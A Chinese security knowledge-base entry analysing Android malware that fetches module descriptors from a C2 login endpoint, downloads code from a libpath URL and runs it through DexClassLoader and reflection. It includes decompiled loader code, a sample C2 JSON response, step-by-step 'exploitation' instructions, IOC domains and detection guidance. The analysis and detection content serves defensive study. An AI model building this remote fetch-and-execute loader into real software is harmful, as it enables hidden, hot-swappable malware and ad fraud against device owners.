---
id: mobile-android-c2-sdk-module-dexclassloader-reflection-invoke
title: Android C2 模块化下发：登录响应 JSON 给 libpath/class/method/parameters，DexClassLoader 动态加载 SDK 模块并反射调用，exp 控制刷新间隔
type: scenario
domain: mobile
path: mobile/android
technique: android-c2-sdk-libpath-dexclassloader-reflection-invoke
tags:
- android
- malware
- c2
- dexclassloader
- dynamic-loading
- reflection
- modular-payload
- plugin
- update
cve: []
severity: medium
confidence: high
status: verified
created: '2026-12-19'
updated: '2026-12-19'
verification:
  verified_by: V1388
  verified_at: '2026-12-19T16:53:58+08:00'
  notes: 已对照原文 content.md 核对：sdk.mobbt.com/auth/sdk/login 返回 sdk JSON、sdk_data 解析(lp/libpath、start/stop 的 class/method/parameters)、exp 600 秒刷新、invokeClass 中 this.dexClassLoader.loadClass + invokeMethod 反射调用、rtb/mpb 模块与服务器可增删模块，均与原文反编译片段一致(DexClassLoader 为按字段名 dexClassLoader 的合理表述)；原文无版本信息未设 affected_versions；dedup 候选(加固脱壳、Joker 两阶段等)非同链 new。
url: /docs/mobile/android/mobile-android-c2-sdk-module-dexclassloader-reflection-invoke/
draft: false
kb_aliases:
- C2 下发 SDK 模块
- libpath 动态模块下载
- sdk_data class method parameters
- DexClassLoader 反射调用 C2 指令
- 可更新恶意模块
- login 返回 sdk 列表
---

## 一句话结论

恶意 Android 应用首次启动向 C2 登录接口（`sdk.mobbt.com/auth/sdk/login`）发 GET，C2 返回 JSON 列表：每项含模块名（如 `rtb`/`mpb`）、`libpath`（模块下载 URL）、`sdk_data`（start/stop 的 `class`、`method`、`parameters`）以及 `exp`（刷新间隔秒数，如 600）；客户端把每项解析成 SDKData，用 `dexClassLoader.loadClass(className)` + `invokeMethod(ctx, parameters, class, method)` 反射执行下载模块——服务端可随时新增/替换功能模块，不必更新 APK。

## 原理

- **命令即数据**：C2 的登录响应是一个 JSON 数组，数组每项一个“模块命令”。应用解析 `sdk_data` 的每个对象（键为模块名，值为对象）：
  ```java
  JSONArray v11_2 = v11_1.optJSONArray("sdk_data");
  while (v2 < v11_2.length()) {
      SDKData v1_1 = new SDKData();
      JSONObject v3_1 = v11_2.optJSONObject(v2);
      Object v4 = v3_1.keys().next();
      JSONObject v5 = new JSONObject(v3_1.optString((String) v4));
      String v3_2 = v5.optString("lp");          // libpath：模块下载 URL
      JSONObject v6 = v5.optJSONObject("start"); // {method, class, parameters}
      v1_1.setStartPair(Pair.create(v6.optString("class"), v6.optString("method")));
      v5 = v5.optJSONObject("stop");
      v1_1.setStopPair(Pair.create(v5.optString("class"), v5.optString("method")));
      v1_1.setName((String) v4);
      v1_1.setLibpath(v3_2);
      v1_1.setParameters(v6.optString("parameters"));
      v0_3.add(v1_1);
      v2++;
  }
  this.updateSDKData(v0_3);
  ```
  原文 JSON 里字段名同时出现 `libpath` 与解析代码里的 `lp`（同义：模块 URL）；`exp` 字段指定下一次向服务器拉取 sdk 的间隔（示例 10 分钟 / 600 秒）。
- **统一反射入口**：无论模块是什么功能，客户端加载/运行代码都一样：
  ```java
  private void invokeClass(Pair arg4) throws ReflectionException {
      try {
          this.invokeMethod(this.ctx, this.parameters,
              this.dexClassLoader.loadClass(arg4.first), arg4.second);
          return;
      } catch (ClassNotFoundException v4) {
          ThrowableExtension.printStackTrace(v4);
          throw new ReflectionException("Classes Not Found");
      }
  }
  ```
  即 `DexClassLoader` 加载 `libpath` 下载到本地的模块（dex/apk/jar 或 jar 占位），再按 `start` 的类名+方法名反射调用并把 `parameters` 传给方法。
- **可迭代的模块生态**：服务器可以更新和更改 sdk 模块或添加新模块（原文观察到 `rtb`、`mpb` 等；`mpb` 负责广告点击），模块内部还可再向 C2 领取自己的指令（如 `parameters: fetch` 指向 `act.mobbt.com/actions/mb/view`）。
- **为什么危险**：APK 本体只保留通用加载器，恶意能力以模块形式后置、可热更新；商店静态审查看到的功能可能极少，很晚才把模块变恶意（原文提到早期版本干净，2018 年 6 月才加入 clickfraud 模块）。

## 触发条件

- 应用安装在 Android 设备上且可运行 JS/联网，具备 `INTERNET` 权限。
- C2 登录接口可达且返回合法 JSON；`libpath` 下载地址可达，下载的模块能被 `DexClassLoader` 加载到应用可写目录。
- 应用实现了通用 `DexClassLoader` + 反射调用分发（类名/方法名/参数来自 C2）。

## 利用步骤

1. 首次启动：`GET http://sdk.mobbt.com/auth/sdk/login`，解析响应中的 `sdk_data` 数组与 `exp`。
2. 对每项模块（如 `rtb`、`mpb`）读取 `libpath`（`lp`）下载模块文件，构建 `DexClassLoader` 加载。
3. 解析 `start.class` / `start.method` / `start.parameters`，反射调用 `invokeMethod(ctx, parameters, loadClass(class), method)` 启动模块；`stop` 对登记停止调用的类/方法。
4. 按 `exp` 间隔（如 600 秒）重新登录刷新 SDK 列表，服务端借此增删/热替换模块。
5. 模块内再向自己的 C2 接口取指令（如 `act.mobbt.com/actions/mb/view` 的 `parameters: fetch`）。

## PoC

C2 响应结构（按原文描述整理）：

```json
{
  "exp": 600,
  "sdk_data": [
    {
      "mpb": {
        "libpath": "http://<c2>/<module>.jar",
        "start": {"class": "<pkg>.<Class>", "method": "<method>", "parameters": "fetch"},
        "stop":  {"class": "<pkg>.<Class>", "method": "<stopMethod>"}
      }
    }
  ]
}
```

反射调用（反编译片段）：

```java
private void invokeClass(Pair arg4) throws ReflectionException {
    try {
        this.invokeMethod(this.ctx, this.parameters,
            this.dexClassLoader.loadClass(arg4.first), arg4.second);
        return;
    } catch (ClassNotFoundException v4) {
        ThrowableExtension.printStackTrace(v4);
        throw new ReflectionException("Classes Not Found");
    }
}
```

## 变体与关联

- 同篇的广告点击欺诈模块见 [[mobile-android-clickfraud-fake-ios-ua-zero-size-window-ad-click]]；保活部分见 [[mobile-android-syncadapter-periodic-sync-force-stop-revive]]。
- 同类动态加载/插件化：[[mobile-android-joker-pioneer-sms-two-stage-dex-des-c2-ais-subscription]]（Joker 家族 midi→png 两阶段 DexClassLoader 投放）、[[mobile-android-joker-beauty-wallpaper-dex-webview-sms]]、[[mobile-android-create-package-context-include-code-plugin-execution]]（createPackageContext 加载同前缀包代码）。
- 边界：模块文件无法下载、DexClassLoader 所在目录不可写或被系统限制加载外部 dex；C2 返回结构变更或类名不存在（抛 `ReflectionException("Classes Not Found")`）时模块不执行；`invokeMethod` 的具体参数反射逻辑原文未贴全。

## 检测与防御

- 检测：应用在启动时访问可疑登录接口并解析含 `libpath`/`sdk_data`/`start`/`stop`/`exp` 的 JSON；随后从网络下载 `.jar/.dex/.apk` 并用 `DexClassLoader` 加载、反射调用陌生类名（Hook `DexClassLoader`/`loadDex`/`ClassLoader.loadClass` 可抓）。
- 静态：搜索 `dexClassLoader.loadClass(...)`、`invokeMethod` 与 JSON 字段 `libpath`、`sdk_data`、`parameters`、`exp` 的组合特征。
- 网络：IOC 域名 `sdk.mobbt.com`、`act.mobbt.com`、`ads.mobbt.com` 的 DNS/HTTP 记录；同一应用周期性（如 600 秒）重复登录拉取 JSON 列表。 
- 防御：禁止安装来源不明应用或用 MDM 黑名单；限制应用动态加载外部代码（Android 平台收紧非系统应用动态加载 dex 的策略）；阻断 IOC 域名。
